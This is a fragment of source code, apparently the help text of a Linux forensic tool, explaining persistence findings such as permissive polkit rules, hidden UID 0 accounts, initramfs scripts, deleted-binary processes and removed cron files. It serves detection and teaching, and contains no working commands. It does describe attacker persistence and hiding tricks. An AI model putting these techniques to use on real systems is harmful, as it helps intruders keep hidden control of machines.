        r#"polkit decides whether a normal user may do an administrator's job, like installing software. A rule can answer "yes, without asking for a password"."#,
        r#"Desktops let you connect to Wi-Fi without a password thanks to such a rule. A rule that answers yes to everything for user `ana` makes that account an administrator in all but name."#,
    ),
    (
        "Second account with UID 0",
        r#"Linux recognises the administrator by a number, 0, not by the name "root". Any account with that number is the administrator."#,
        r#"An account `support` whose number in `/etc/passwd` is 0 has all of root's power, and somebody looking for logins by "root" will not see it."#,
    ),
    (
        "Script or file inside the initramfs",
        r#"Before Linux mounts its disk it runs a tiny temporary system from a single file in `/boot`. Whatever is inside that file runs first, and almost nobody looks inside it."#,
        r#"It normally only unlocks and mounts the disk. A script added to it can put the attacker's files back on the real disk at every boot, even after they were found and deleted."#,
    ),
    (
        "Suspicious running process",
        r#"Not a way of staying on the machine, but a sign that something is: a program that is running although its file has been deleted, or that runs from a temporary folder."#,
        r#"Malware often deletes its own file once started, so there is nothing on disk to scan. A process whose program was `/tmp/.x (deleted)` is exactly that; the entry that brings it back after a reboot is somewhere else in this timeline."#,
    ),
    (
        "File of the persistence surface, deleted or changed",
        r#"A file that used to be in one of the places Linux starts things from, and is gone or was changed. The file system's own notes still remember it."#,
        r#"An attacker creates `/etc/cron.d/sync`, uses it for a week and deletes it on the way out. The folder looks clean today; the file system's journal still shows the file was there, and when it was removed."#,
    ),
    (
        "Persistence entry",
        r#"Something set up to run by itself, without anybody starting it: when the machine boots, when someone logs in, or on a schedule."#,
        r#"A legitimate one keeps your antivirus running. A malicious one brings the attacker's program back after every reboot, which is why finding and removing all of them matters."#,
    ),
];
